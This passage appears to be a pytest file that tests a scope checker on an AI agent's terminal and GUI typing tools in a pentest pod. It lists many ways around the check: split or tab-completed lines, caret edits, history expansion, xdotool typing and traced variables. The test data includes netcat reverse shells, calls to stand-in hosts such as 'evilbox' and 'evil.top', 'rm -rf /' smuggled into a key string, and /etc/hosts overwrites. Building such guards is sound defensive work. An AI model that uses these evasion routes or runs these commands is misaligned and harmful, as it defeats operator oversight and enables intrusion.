"""The scope check of typed lines (`mcp/panes.py`, `mcp/linecheck.py`): the line assembled across session_send, gui_type
and gui_key calls, a pane line the keys cannot spell (read at Enter), the variables a session traced, remote panes, and
the order in which display calls reach the display."""
import asyncio
from typing import cast

import pytest
from fixtures.linecheck_scope import exec_line
from fixtures.pod import DirPod, EditorPane, ShellPane, VimPane, pane_snapshot, scripted_exec
from fixtures.pod import Sessions as _Sessions
from fixtures.worker import refused_text, scope_call, send_tool, tool_text
from fixtures.worker import scope_ctx as _scope_ctx

from magi.exec.service import ExecRefused, ExecService
from magi.mcp.linecheck import history_designator
from magi.mcp.worker import OUT_UNDECLARED, build_worker_mcp


def test_session_send_checks_the_line_assembled_across_calls_at_enter(tmp_path):
    ctx = _scope_ctx(tmp_path)
    fx = _Sessions(f"pod-{tmp_path.name}")
    ctx.exec = cast(ExecService, fx)
    mcp = build_worker_mcp(ctx)

    def send(text, enter=True, c=ctx):
        return asyncio.run(build_worker_mcp(c).call_tool("session_send", {"name": "s", "text": text, "enter": enter})
                           if c is not ctx else mcp.call_tool("session_send", {"name": "s", "text": text, "enter": enter}))

    assert tool_text(send("nc 10.0.", enter=False)) == "sent"
    assert tool_text(send("0.9 80", enter=False)) == "sent"          # an unfinished line is not a contact yet
    assert "out of scope" in refused_text(send(""))                  # Enter: the assembled `nc 10.0.0.9 80`
    assert not any(e for _, _, e in fx.sent)                         # no Enter reached the session
    assert "out of scope" in refused_text(send("", enter=True))      # the line is still there
    assert tool_text(send("\x15", enter=False)) == "sent"            # Ctrl-U clears it
    assert tool_text(send("nc 10.0.0.1 80")) == "sent"

    assert tool_text(send("nc 10.0.0.1", enter=False)) == "sent"
    assert "out of scope" in refused_text(send("\x7f9 80"))          # backspace edits the checked line
    send("\x03", enter=False)                                        # Ctrl-C drops it
    assert "out of scope" in refused_text(send("nc 10.0.0.9 80\n", enter=False))   # a newline in the text is Enter

    # a resumed worker (a new context on the same pod session) inherits the unfinished line
    send("nc 10.0.", enter=False)
    again = _scope_ctx(tmp_path / "again")
    again.exec = cast(ExecService, fx)
    assert "out of scope" in refused_text(send("0.9 80", c=again))
    asyncio.run(mcp.call_tool("session_close", {"name": "s"}))        # a closed session forgets its line
    assert tool_text(send("0.9 80", c=again)) == "sent"


def test_a_session_name_is_its_panes_own_so_no_two_names_share_a_pane(tmp_path):
    """A session name is 1-40 letters, digits, `-` or `_`; any other is refused before it reaches the pod, so one pane
    has one name and no line typed in pieces is checked apart from its pane."""
    fx = _Sessions(f"pod-{tmp_path.name}")
    call = scope_call(tmp_path, fx)

    assert tool_text(call("session_send", name="a-b", text="nc 10.0.0.", enter=False)) == "sent"
    for alias in ("a.b", "a b", "a-b" + "x" * 38, ""):
        for tool, arguments in (("session_send", {"text": "9 80"}), ("session_open", {}), ("session_close", {})):
            refused_text(call(tool, name=alias, **arguments))
    assert fx.sent == [("a-b", "nc 10.0.0.", False)] and fx.closed == []
    assert OUT_UNDECLARED in refused_text(call("session_send", name="a-b", text="9 80"))   # the pane's one line
    assert tool_text(call("session_send", name="x_" + "y" * 38, text="id")) == "sent"      # 40 characters
    reached = []
    svc = scripted_exec(lambda *args, **kw: reached.append(args) or (0, "", ""))
    for alias in ("a.b", "a" * 41):
        with pytest.raises(ExecRefused):
            svc.session_open(alias)
    assert reached == []


def test_gui_type_checks_what_the_focused_field_holds_across_calls(tmp_path):
    ctx = _scope_ctx(tmp_path, role="screen")

    class _Gui:
        def __init__(self):
            self.done: list[str] = []

        def type(self, text):
            self.done.append(f"type:{text}")
            return f"typed {len(text)} chars"

        def key(self, keys):
            self.done.append(f"key:{keys}")
            return f"pressed {keys}"

    gui = _Gui()
    ctx.gui = gui
    ctx.exec = cast(ExecService, type("Pod", (), {"container_name": f"pod-{tmp_path.name}"})())
    mcp = build_worker_mcp(ctx)

    def call(tool, **args):
        return asyncio.run(mcp.call_tool(tool, args))

    call("gui_type", text="10.0.")
    assert "out of scope" in refused_text(call("gui_type", text="0.9"))        # the field would read 10.0.0.9
    call("gui_key", keys="BackSpace BackSpace BackSpace BackSpace BackSpace")    # the field is empty again
    ctx.store.apply({"kind": "scope.rule", "host": "10.0.0.123", "action": "allow"}, actor="operator")
    call("gui_type", text="10.0.0.123")
    assert "out of scope" in refused_text(call("gui_key", keys="BackSpace"))   # BackSpace leaves 10.0.0.12
    call("gui_key", keys="BackSpace BackSpace Return")                          # 10.0.0.1 submits
    assert gui.done[-1] == "key:BackSpace BackSpace Return"
    assert "types a character" in refused_text(call("gui_key", keys="1 0 period 0 period 0 period 9 Return"))
    call("gui_type", text="P@ssw0rd123!")                                       # ordinary text passes
    assert "keys:" in refused_text(call("gui_key", keys="ctrl+l; rm -rf /"))
    assert "button must be" in refused_text(call("gui_click", x=1, y=1, button="nose"))


def test_an_exec_line_driving_the_display_through_xdotool_is_checked_as_a_typed_line(tmp_path):
    """xdotool/ydotool/xte type on the display, so their text is checked as the focused field holds it, on exec, job
    and typed lines; text that cannot be seen (`--file`, `--args`, an expansion, `%`) is refused."""
    ctx = _scope_ctx(tmp_path)
    from magi.mcp.worker import ToolRefused
    with pytest.raises(ToolRefused):
        exec_line(ctx, ctx.exec, "export DISPLAY=:2; xdotool type 'nc evilbox 80'; xdotool key Return")
    with pytest.raises(ToolRefused):
        exec_line(ctx, ctx.exec, "xdotool type 'curl evil.top'")
    with pytest.raises(ToolRefused):
        exec_line(ctx, ctx.exec, "xte 'str nc evilbox 80'")
    for hidden in ("xdotool type --file /tmp/x.txt", "xdotool type --args 1 'nc evilbox 80'", 'xdotool type "$H"',
                   "xdotool type `cat t.txt`", "xdotool type %1"):
        with pytest.raises(ToolRefused, match="the display text cannot be checked"):
            exec_line(ctx, ctx.exec, hidden)
    with pytest.raises(ToolRefused, match="evilbox"):
        exec_line(ctx, ctx.exec, "xdotool type --delay 25 'nc evilbox 80'")   # type's options come first
    with pytest.raises(ToolRefused, match="evilbox"):
        exec_line(ctx, ctx.exec, "xdotool type 'nc evil'; xdotool type 'box 80'")   # one field, as typed
    assert exec_line(ctx, ctx.exec, "xdotool key Return") == ""
    assert exec_line(ctx, ctx.exec, "xdotool type 'plain words' && xdotool key Return") == ""
    assert exec_line(ctx, ctx.exec, "echo not xdotool at all") == ""
    send = send_tool(_scope_ctx(tmp_path / "s"), _Sessions(f"pod-{tmp_path.name}"))       # a line typed into a pane
    assert "evilbox" in refused_text(send("export DISPLAY=:2; xdotool type 'nc evilbox 80'"))
    (tmp_path / "j").mkdir()
    pod = DirPod(tmp_path / "j")
    job = scope_call(tmp_path / "j", pod)("job_start", command="xdotool type 'nc evilbox 80'")
    assert "evilbox" in refused_text(job) and pod.ran == []


def test_a_batch_of_display_calls_reaches_the_display_in_the_order_it_was_issued(tmp_path):
    """Display calls run concurrently still reach the display in issue order, so a Return submits what was typed
    before it."""
    import time
    ctx = _scope_ctx(tmp_path, role="screen")

    class _SlowGui:
        def __init__(self):
            self.done: list[str] = []

        def click(self, x, y, button, double):
            time.sleep(0.2)                                            # the slowest call is the first issued
            self.done.append("click")
            return "clicked"

        def type(self, text):
            time.sleep(0.05)
            self.done.append(f"type:{text}")
            return f"typed {len(text)} chars"

        def key(self, keys):
            self.done.append(f"key:{keys}")
            return f"pressed {keys}"

    gui = _SlowGui()
    ctx.gui = gui
    ctx.exec = cast(ExecService, type("Pod", (), {"container_name": f"pod-{tmp_path.name}"})())
    mcp = build_worker_mcp(ctx)

    async def batch():
        return await asyncio.gather(mcp.call_tool("gui_click", {"x": 1, "y": 1}),
                                    mcp.call_tool("gui_type", {"text": "nc 10.0.0.1 80"}),
                                    mcp.call_tool("gui_key", {"keys": "Return"}))
    asyncio.run(batch())
    assert gui.done == ["click", "type:nc 10.0.0.1 80", "key:Return"]


def test_session_send_vim_escape_sequence_passes(tmp_path):
    fx = VimPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send("i", enter=False)) == "sent"
    assert tool_text(send("seen 10.0.0.1 and 10.0.0.9", enter=False)) == "sent"
    assert tool_text(send("\x1b", enter=False)) == "sent"            # Escape: the line is no longer the keys
    assert tool_text(send(":wq")) == "sent"                          # Enter checks the pane line `:wq`
    assert fx.ran == [":wq"] and fx.text == "seen 10.0.0.1 and 10.0.0.9" and fx.captures == 1
    assert tool_text(send("ihello\x1b:q!")) == "sent"                # the same in one call
    assert fx.ran == [":wq", ":q!"] and fx.captures == 2


def test_session_send_tab_completion_is_checked_on_the_pane_line_at_enter(tmp_path):
    fx = ShellPane(f"pod-{tmp_path.name}", {"ju": "jump.evil.top", "10.0.0.": "10.0.0.1"})
    send = send_tool(_scope_ctx(tmp_path), fx)
    r = refused_text(send("ssh ju\t"))
    assert "out of scope" in r and "ssh jump.evil.top" in r            # the completed line, as the pane shows it
    assert fx.sent == [("s", "ssh ju\t", False)] and fx.submitted == []   # its keys were typed; Enter was not
    assert fx.line == "ssh jump.evil.top"                              # the refusal clears nothing
    assert "out of scope" in refused_text(send(""))                   # still unknown: the pane is read again
    assert fx.captures == 2 and fx.submitted == []
    send("\x03", enter=False)
    assert tool_text(send("nc 10.0.0.\t 80")) == "sent"                # completes in scope: Enter goes through
    assert fx.submitted == ["nc 10.0.0.1 80"]
    assert tool_text(send("id")) == "sent" and fx.captures == 3        # the next line is the keys again
    assert fx.submitted == ["nc 10.0.0.1 80", "id"]

    # a known line refused by the keys stops the call before any key reaches the pane
    sent = len(fx.sent)
    assert "out of scope" in refused_text(send("nc 10.0.0.9 80\nls\t"))
    assert len(fx.sent) == sent and fx.captures == 3


def test_session_send_cursor_edited_line_is_checked_on_the_pane_line(tmp_path):
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send("nc 10.0.0.1 80", enter=False)) == "sent"
    assert tool_text(send("\x1b[D" * 3 + "9", enter=False)) == "sent"   # the caret moves back: 10.0.0.19
    r = refused_text(send(""))
    assert "out of scope" in r and "nc 10.0.0.19 80" in r and fx.submitted == []
    send("\x03", enter=False)
    assert tool_text(send("nc 10.0.0.1 0\x1b[D8")) == "sent"           # an in-scope edit: `nc 10.0.0.1 80`
    assert fx.submitted == ["nc 10.0.0.1 80"]


def test_session_send_refuses_enter_when_the_pane_cannot_be_read(tmp_path):
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    fx.fail = True
    r = refused_text(send("ls\t"))
    assert "could not be read" in r and "can't find pane" in r
    assert fx.submitted == [] and fx.line == "ls"                      # Enter refused, the line left as typed
    fx.fail = False
    assert tool_text(send("")) == "sent" and fx.submitted == ["ls"]    # once readable, the line is checked and sent


class _Rows(ShellPane):
    """`ShellPane` in a pane `width` columns wide, its line read by the service's own `session_line` (`pane`): the prompt
    line takes the rows it needs, which the shell marks as wrapped (bash) or leaves unmarked (zsh: `marks=False`)."""
    def __init__(self, name: str, *, marks: bool, width: int = 40):
        super().__init__(name)
        self.marks, self.width = marks, width
        self.pane = scripted_exec(lambda script, **kw: (0, self._snapshot(), ""))

    def _snapshot(self) -> str:
        prompt = "[exegol] /workspace # "
        text = prompt + self.line
        rows = [text[i:i + self.width] for i in range(0, len(text), self.width)]
        marked = range(len(text) // self.width) if self.marks else ()
        return pane_snapshot(rows + [""] * 4, (len(prompt) + self.caret) // self.width, self.width, marked=marked)

    def session_line(self, name):
        return self.pane.session_line(name)


def test_session_send_refuses_enter_when_the_pane_may_show_part_of_the_line(tmp_path):
    """A line that may begin above the row read (zsh marks no wrapped row) is refused at Enter and left typed, never
    checked on its tail; bash marks its wraps, so its long line is checked whole."""
    long = "nc 10.0.0.9 80" + " -v" * 12                        # its last row holds no destination
    zsh = _Rows(f"pod-{tmp_path.name}-zsh", marks=False)
    send = send_tool(_scope_ctx(tmp_path / "zsh"), zsh)
    r = refused_text(send(long + "\t"))
    assert "may show only part of the session line" in r and "exec or job_start" in r, r
    assert zsh.submitted == [] and zsh.line == long                    # Enter refused, the line left as typed
    send("\x03", enter=False)
    assert tool_text(send("nc 10.0.0.1 80\t")) == "sent" and zsh.submitted == ["nc 10.0.0.1 80"]
    bash = _Rows(f"pod-{tmp_path.name}-bash", marks=True)
    send = send_tool(_scope_ctx(tmp_path / "bash"), bash)
    r = refused_text(send(long + "\t"))
    assert "out of scope" in r and long in r, r                         # read whole: its destination is seen
    send("\x03", enter=False)
    assert tool_text(send("nc 10.0.0.1 80" + " -v" * 12 + "\t")) == "sent"


def test_session_send_plain_lines_use_the_typed_buffer_not_the_pane(tmp_path):
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send("nc 10.0.0.1 80")) == "sent"
    assert "out of scope" in refused_text(send("nc 10.0.0.9 80"))
    assert tool_text(send("nc 10.0.", enter=False)) == "sent"
    assert "out of scope" in refused_text(send("0.9 80"))
    assert fx.captures == 0 and fx.submitted == ["nc 10.0.0.1 80"]
    assert fx.sent == [("s", "nc 10.0.0.1 80", True), ("s", "nc 10.0.", False)]


def test_session_send_keys_shells_apply_differently_are_checked_on_the_pane_line(tmp_path):
    """A key whose effect differs between shells, locales or the timing of a send makes the session line unknown, so
    its Enter checks the line the pane shows."""
    for k, (sends, shown) in enumerate(((("curl evil.top|x\x17-V",), "curl evil.top|-V"),
                                        (("nc 10\u0301\x7f.0.0.1 80",), "nc 1.0.0.1 80"),
                                        (("curl ", " --\x1aevil.top"), "curl evil.top"),
                                        (("\x03Xnc 10.0.0.9 80",), "nc 10.0.0.9 80"),
                                        (("echo evilXtop\n", "curl !$:s/X/./ -s"), "curl evil.top -s"))):
        fx = EditorPane(f"pod-{tmp_path.name}-{k}")
        send = send_tool(_scope_ctx(tmp_path / str(k)), fx)
        *before, last = sends
        for keys in before:
            assert tool_text(send(keys, enter=False)) == "sent"
        r = refused_text(send(last))
        assert f"the session line reads '$ {shown}'" in r and "out of scope" in r, r
        assert fx.captures == 1 and fx.line == shown and shown not in fx.submitted


@pytest.mark.parametrize("line,designator", [("true; curl http://!$/", "!$/"), ("!!", "!!"), ("echo !c", "!c"),
                                             ('echo "!$"', '"!$"'), ("^echo^curl", "^"), ("echo x!|cat", "!|cat"),
                                             ("echo k!-1", "!-1")])
def test_session_send_refuses_enter_on_a_line_the_shell_would_history_expand(tmp_path, line, designator):
    """A line holding a history expansion is refused at Enter: the shell would expand it into text that neither the
    keys nor the pane show."""
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send("echo 10.0.0")) == "sent"
    r = refused_text(send(line))
    assert "history expansion" in r and designator.split('"')[-1].rstrip('/') in r, r
    assert line not in fx.submitted


def test_a_pane_line_showing_a_backslash_before_the_bang_is_still_a_designator():
    """zsh's line editor shows a typed `!` as `\\!` in the pane, the same as a typed `\\!`: the pane line cannot tell
    them apart, so the rule reads both as the designator (a typed `\\!` stays a known line, checked from its keys)."""
    assert history_designator("true; curl http://\\!$/") == "!$/"
    assert history_designator("echo \\!!") == "!!"
    assert history_designator("echo '\\!$'") is None


@pytest.mark.parametrize("line", ["echo '!$'", "echo A #!$", "[ ! -f x ] && echo B", "echo a!=b", "echo !",
                                  "sleep 1 & echo PID=$!; wait", "echo B!; echo x", "echo \\!x"])
def test_a_bang_the_shell_leaves_alone_passes_at_enter(tmp_path, line):
    """A `!` that zsh and bash leave literal does not refuse the line, and one with a typed backslash keeps the line
    known: it is checked from its keys, not from the pane, which would show a designator."""
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send(line)) == "sent"
    assert fx.submitted[-1] == line


def test_session_send_refuses_ctrl_c_or_ctrl_z_after_an_enter_in_the_same_send(tmp_path):
    """A Ctrl-C, Ctrl-Z or Ctrl-\\ after an Enter in one send is refused before any key is sent: the terminal would
    drop lines already checked, whose variables are traced."""
    fx = EditorPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    for keys in ("H=10.0.0.1\nsleep 9\x03", "id\n\x1a", "id\r\x1c"):
        assert "of its own" in refused_text(send(keys, enter=False))
    assert fx.sent == []
    assert tool_text(send("sleep 9", enter=True)) == "sent" and tool_text(send("\x03")) == "sent"
    assert tool_text(send("nc 10.0.0.1 80\x03", enter=False)) == "sent" and fx.captures == 0


def test_gui_typed_text_stays_literal_tab_and_escape_keys_separate_fields(tmp_path):
    ctx = _scope_ctx(tmp_path, role="screen")
    done: list[str] = []
    ctx.gui = type("G", (), {"type": lambda s, t: done.append(t) or "typed",
                             "key": lambda s, k: done.append(k) or "pressed"})()
    ctx.exec = cast(ExecService, type("Pod", (), {"container_name": f"pod-{tmp_path.name}"})())
    mcp = build_worker_mcp(ctx)

    def call(tool, **args):
        return asyncio.run(mcp.call_tool(tool, args))

    assert "gui_key" in refused_text(call("gui_type", text="10.0.0.1\x1b[D9"))   # no readable line to follow keys
    call("gui_type", text="admin")
    call("gui_key", keys="Escape")                                              # Escape leaves the field
    call("gui_type", text="10.0.0.1")
    assert "out of scope" in refused_text(call("gui_type", text="9"))           # the field reads admin\t10.0.0.19
    assert done == ["admin", "Escape", "10.0.0.1"]


def test_gui_caret_moved_by_a_click_or_key_makes_the_field_unknown_until_it_is_retyped(tmp_path):
    """The display has no readable line: after typed text, a click, caret key or paste leaves the field unknown and its
    Return is refused until the field is cleared (ctrl+a ctrl+c) and typed again."""
    ctx = _scope_ctx(tmp_path, role="screen")
    done: list[str] = []
    ctx.gui = type("G", (), {"type": lambda s, t: done.append(t) or "typed",
                             "key": lambda s, k: done.append(k) or "pressed",
                             "click": lambda s, x, y, b, d: done.append(f"click {b}") or "clicked"})()
    ctx.exec = cast(ExecService, type("Pod", (), {"container_name": f"pod-{tmp_path.name}"})())
    mcp = build_worker_mcp(ctx)

    def call(tool, **args):
        return asyncio.run(mcp.call_tool(tool, args))

    call("gui_type", text="0.0.9")
    call("gui_key", keys="Home")                                     # the caret moves to the start
    call("gui_type", text="10.")                                      # the field reads 10.0.0.9
    assert "Return not sent" in refused_text(call("gui_key", keys="Return"))
    assert "Return not sent" in refused_text(call("gui_type", text="\n"))
    assert "Return not sent" in refused_text(call("gui_key", keys="ctrl+a Return"))   # selected, still unknown
    assert "out of scope" in refused_text(call("gui_type", text="10.0.0.9"))          # typed text, on its own
    call("gui_key", keys="ctrl+a ctrl+c")
    assert "Return not sent" in refused_text(call("gui_key", keys="Return"))          # a program's field still holds it
    call("gui_type", text="10.0.0.1")                                 # replaces the selection: a known field
    call("gui_key", keys="Return")
    assert done == ["0.0.9", "Home", "10.", "ctrl+a ctrl+c", "10.0.0.1", "Return"]

    for move in ({"tool": "gui_click", "x": 5, "y": 5}, {"tool": "gui_key", "keys": "Left Left"},
                 {"tool": "gui_key", "keys": "shift+End"}, {"tool": "gui_key", "keys": "ctrl+v"},
                 {"tool": "gui_click", "x": 5, "y": 5, "double": True}):
        call("gui_type", text="10.0.0.1")
        tool = move.pop("tool")
        call(tool, **move)
        assert "Return not sent" in refused_text(call("gui_key", keys="Return")), (tool, move)
        call("gui_key", keys="ctrl+a ctrl+c BackSpace")               # cleared: an empty, known field
        call("gui_key", keys="Return")

    call("gui_click", x=5, y=5)                                       # nothing typed: a click starts a new field
    call("gui_type", text="10.0.0.1")
    call("gui_key", keys="Return")
    call("gui_click", x=5, y=5, button="middle")                      # a middle click pastes into it
    assert "Return not sent" in refused_text(call("gui_key", keys="Return"))
    assert "control character" in refused_text(call("gui_type", text="\x01x"))       # the keys' marks are not typed


def test_session_lines_trace_variables_set_on_earlier_checked_lines(tmp_path):
    """session_send: a variable set on an earlier checked line of the session counts, one set on a refused line does
    not, and a change of the pane's shell or a closed session forgets it."""
    ctx = _scope_ctx(tmp_path)
    fx = _Sessions(f"pod-{tmp_path.name}")
    ctx.exec = cast(ExecService, fx)
    mcp = build_worker_mcp(ctx)

    def send(text):
        return asyncio.run(mcp.call_tool("session_send", {"name": "s", "text": text}))

    def refused(text):
        r = refused_text(send(text))
        send_clear = asyncio.run(mcp.call_tool("session_send", {"name": "s", "text": "\x15", "enter": False}))
        assert tool_text(send_clear) == "sent"
        return r

    assert tool_text(send("export T=evilbox")) == "sent"                # an assignment contacts nothing
    assert f"{OUT_UNDECLARED}: evilbox" in refused("nmap -p- $T")        # the earlier line's value
    assert tool_text(send("U=10.0.0.1\nnc $U 80")) == "sent"           # an earlier line of the same send
    assert f"{OUT_UNDECLARED}: evilbox" in refused("G=evilbox; nc evilbox 80")
    assert tool_text(send("nmap $G")) == "sent"                         # the refused line set nothing
    assert tool_text(send("H=evilbox")) == "sent"
    assert f"{OUT_UNDECLARED}: evilbox" in refused("nc $H 80")
    assert tool_text(send("H=$(curl -s http://10.0.0.1/h)")) == "sent"
    assert tool_text(send("nc $H 80")) == "sent"                        # command output: no value from there on
    assert tool_text(send("ssh root@10.0.0.1")) == "sent"              # the pane's shell is the remote one now
    assert tool_text(send("nmap $T")) == "sent"                         # forgotten with the shell it was set in
    assert tool_text(send("export T=evilbox")) == "sent"
    assert f"{OUT_UNDECLARED}: evilbox" in refused("nmap $T")
    assert tool_text(send("A=(10.0.0.1 evilbox)")) == "sent"            # an array holds each element's value
    assert f"{OUT_UNDECLARED}: evilbox" in refused("nmap ${A[1]}")
    asyncio.run(mcp.call_tool("session_close", {"name": "s"}))
    assert tool_text(send("nmap $T")) == "sent"                         # forgotten when the session closes
    assert not any("evilbox" in t and e for _, t, e in fx.sent if "nc" in t)


def test_a_line_typed_after_others_in_one_send_is_read_where_their_cds_leave_the_pane(tmp_path):
    """session_send: a line typed after others in one send is read where their `cd` and `pushd` leave the pane, so its
    scripts, lists and written configurations are checked there."""
    fx = _Sessions(f"pod-{tmp_path.name}", files={
        "x.sh": "curl http://10.0.0.1/\n", "sub/x.sh": "nc evilbox 80\n", "sub/y.sh": "nc evilbox 80\n",
        "sub/t.txt": "evilbox.com\n", "sub/ok.sh": "curl http://10.0.0.1/\n", "ok/x.sh": "curl http://10.0.0.1/\n"})
    send = send_tool(_scope_ctx(tmp_path), fx)
    out = f"(run or read by this command): {OUT_UNDECLARED}: evilbox"
    for text, path in (("cd sub\nbash x.sh", "sub/x.sh"), ("cd sub\nbash y.sh", "sub/y.sh"),
                       ("cd sub\n./y.sh", "sub/y.sh"), ("cd sub\necho hi\nnmap -iL t.txt", "sub/t.txt"),
                       ("pushd sub\nsh y.sh", "sub/y.sh"), ("cd ok\ncd ../sub && bash x.sh", "sub/x.sh"),
                       ("cd /workspace/sub\nbash y.sh", "/workspace/sub/y.sh")):
        assert f"{path} {out}" in refused_text(send(text)), text
    for text in ("cd /etc\ncurl -s http://10.0.0.1/h -o hosts", "cd /etc\nls\ncp h hosts", "cd /\ncd etc\ncp h hosts"):
        assert "/etc/hosts is a resolver or tool configuration" in refused_text(send(text)), text
    assert "a bulk delete" in refused_text(send("cd sub\nrm -rf *"))    # where a later line deletes is not read
    assert fx.sent == []
    for text in ("cd sub\nbash ok.sh", "cd ok\nbash x.sh", "cd /etc\necho '10.0.0.1 box' >> hosts",
                 "cd /workspace\ncurl -s http://10.0.0.1/h -o hosts"):
        assert tool_text(send(text)) == "sent", text
    assert fx.sent[0] == ("s", "cd sub\nbash ok.sh", True)


_RemotePane = _Sessions     # a pane's `fg` (its foreground command) and `files` (the pod's) make it a remote pane


def test_session_send_spares_a_run_file_missing_on_the_pod_in_a_remote_pane(tmp_path):
    """A run file missing on the pod passes only while a client of another machine is still in front of the pane; the
    typed line is checked all the same."""
    fx = _RemotePane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    line = "python3 -c \"print(open('/tmp/fmt_new.py').read())\"; echo x | python3 /tmp/fmt_new.py"
    assert "no readable file" in refused_text(send(line))                 # a pod pane: the rule as is
    send("\x15", enter=False)
    assert tool_text(send("sshpass -p pw ssh u@10.0.0.1")) == "sent"
    fx.fg = "sshpass"
    assert tool_text(send(line)) == "sent"                                # missing on the pod: the target's file
    assert f"{OUT_UNDECLARED}: evilbox" in refused_text(send("nc evilbox 80"))   # the typed line is checked as ever
    send("\x15", enter=False)
    fx.fg = "zsh"                                                         # the client exited: a pod pane again
    assert "no readable file" in refused_text(send(line))
    send("\x15", enter=False)
    assert tool_text(send("su -")) == "sent"
    fx.fg = "su"
    assert "no readable file" in refused_text(send(line))                 # su stays on the pod
    send("\x15", enter=False)
    assert tool_text(send("python3")) == "sent"
    fx.fg = "python3"
    assert "no readable file" in refused_text(send(line))                 # and so does a local REPL


@pytest.mark.parametrize(("client", "fg"), [("nc -e /bin/sh 10.0.0.1 80", "nc"), ("nc -nve /bin/sh 10.0.0.1 80", "nc"),
                                            ("nc -vc sh 10.0.0.1 80", "nc"), ("ncat --exe sh 10.0.0.1 80", "ncat"),
                                            ("ncat --sh-e=sh 10.0.0.1 80", "ncat")])
def test_a_netcat_running_a_local_program_leaves_a_pod_pane_however_its_option_is_spelled(tmp_path, client, fg):
    """A netcat that runs a local program (`-e`, `-c`, `--exec`, `--sh-exec`, however spelled) leaves the pane the
    pod's."""
    fx = _RemotePane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send(client)) == "sent"
    fx.fg = fg
    assert "/etc/hosts is a resolver or tool configuration" in refused_text(send("curl -s http://10.0.0.1/h -o /etc/hosts"))
    send("\x15", enter=False)
    assert "no readable file" in refused_text(send("bash /workspace/missing.sh"))


@pytest.mark.parametrize(("client", "fg"), [("nc -lvnp 4444", "nc"), ("ssh localhost", "ssh"),
                                            ("socat - EXEC:bash,pty", "socat"), ("ssh u@10.0.0.1", "ssh")])
def test_a_pod_script_run_through_any_client_is_still_checked(tmp_path, client, fg):
    """A run file that exists on the pod is read and checked whatever client holds the pane."""
    fx = _RemotePane(f"pod-{tmp_path.name}", files={"/tmp/x.sh": "nc evilbox 80\n"})
    send = send_tool(_scope_ctx(tmp_path), fx)
    assert tool_text(send(client)) == "sent"
    fx.fg = fg
    assert f"/tmp/x.sh (run or read by this command): {OUT_UNDECLARED}: evilbox" in refused_text(send("bash /tmp/x.sh"))


@pytest.mark.parametrize(("client", "fg", "remote"), [
    ("ssh localhost nc 10.0.0.1 80", "ssh", False),                       # what ssh runs there takes no terminal here
    ("socat TCP:10.0.0.1:80 SHELL:sh", "socat", False), ("nc -c 'nc 10.0.0.1 81' 10.0.0.1 80", "nc", False),
    ("nc 127.0.0.1 80", "nc", False), ("sudo su -", "sudo", False),
    ("nc -l 127.0.0.1 80", "nc", True), ("bash -c 'ssh u@10.0.0.1'", "ssh", True), ("S=ssh; $S u@10.0.0.1", "ssh", True),
    ("sudo ssh u@10.0.0.1", "sudo", True), ("rlwrap nc 10.0.0.1 80", "rlwrap", True),
    ("impacket-psexec u:pw@10.0.0.1", "python3", True), ("evil-winrm -i 10.0.0.1 -u a", "ruby", True),
    ("evil-winrm -i 10.0.0.1 -u a", "python3", False), ("ssh u@10.0.0.1", "python3", False),   # no script of that one
    ("impacket-psexec u:pw@10.0.0.1", "zsh", False),
    ("sudo ssh u@10.0.0.1 -> exit -> sudo -i", "sudo zsh sudo", False),   # the client exited: the pod's root shell
    ("sudo nc -lvnp 443 -> sudo bash", "zsh sudo", False), ("rlwrap nc -lvnp 443 -> rlwrap sh", "zsh rlwrap", False),
    ("impacket-psexec u:pw@10.0.0.1 -> python3", "zsh python3", False),
    ("sudo nc -lvnp 443 -> sudo -i\t", "zsh sudo", False),                 # read back from the pane at its Enter
    ("sudo ssh u@10.0.0.1\nsudo -i", "sudo", False),                       # in one send: the client was not seen in front
    ("sudo ssh u@10.0.0.1; sudo -i", "sudo", False), ("bash -c 'sudo ssh u@10.0.0.1; sudo -i'", "sudo", False),
    ("sudo -i; sudo ssh u@10.0.0.1", "sudo", True),
    ("sudo ssh u@10.0.0.1 -> sudo -i", "sudo sudo", True),                 # typed on the target
    ("sudo ssh u@10.0.0.1 -> sudo -i\t", "sudo sudo", True), ("sudo ssh u@10.0.0.1 -> id\nsudo -i", "sudo sudo", True),
    ("sudo nc -lvnp 443 -> su - root", "sudo sudo", True), ("rlwrap nc -lvnp 443 -> sudo -i", "rlwrap rlwrap", True),
    ("sshpass -p pw ssh u@10.0.0.1 -> sudo -i", "sshpass sshpass", True),
    ("ssh u@10.0.0.1 -> cat > x.py <<'E'\na=\"\"\"it's\nb=\"\"\"it's\nE\npython3 -", "ssh ssh", True)])   # a file, line by line
def test_a_pane_is_another_machines_only_after_a_client_that_drives_a_shell_there(tmp_path, client, fg, remote):
    """The pane is another machine's (S4) only while a client that drives a shell there, or its script's interpreter,
    is still in front. In `client`, ` -> ` separates sends; `fg` names what is in front after each."""
    fx = ShellPane(f"pod-{tmp_path.name}")
    send = send_tool(_scope_ctx(tmp_path), fx)
    for typed, shown in zip(client.split(" -> "), fg.split(), strict=True):
        assert tool_text(send(typed)) == "sent", typed
        fx.fg = shown
    for line, why in (("bash /workspace/missing.sh", "no readable file"), ("cp h /etc/hosts", "/etc/hosts is a resolver")):
        if remote:
            assert tool_text(send(line)) == "sent", line
        else:
            assert why in refused_text(send(line)), line
            send("\x15", enter=False)


@pytest.mark.parametrize(("line", "kept"), [
    ("su -c id", True), ("sudo id", True), ("docker exec c ls", True), ("screen -dmS w id", True),
    ("kubectl get pods", True), ("kubectl logs web-0", True), ("docker ps", True), ("kubectl exec -it p -- sh", False),
    ("docker run -it alpine", False), ("mysql -h 10.0.0.1 -e 'show tables'", True), ("mysql -h 10.0.0.1", False),
    ("su -", False), ("sudo -i", False), ("su -c bash", False), ("su -c \"$CMD\"", True), ("docker exec -it c sh", False),
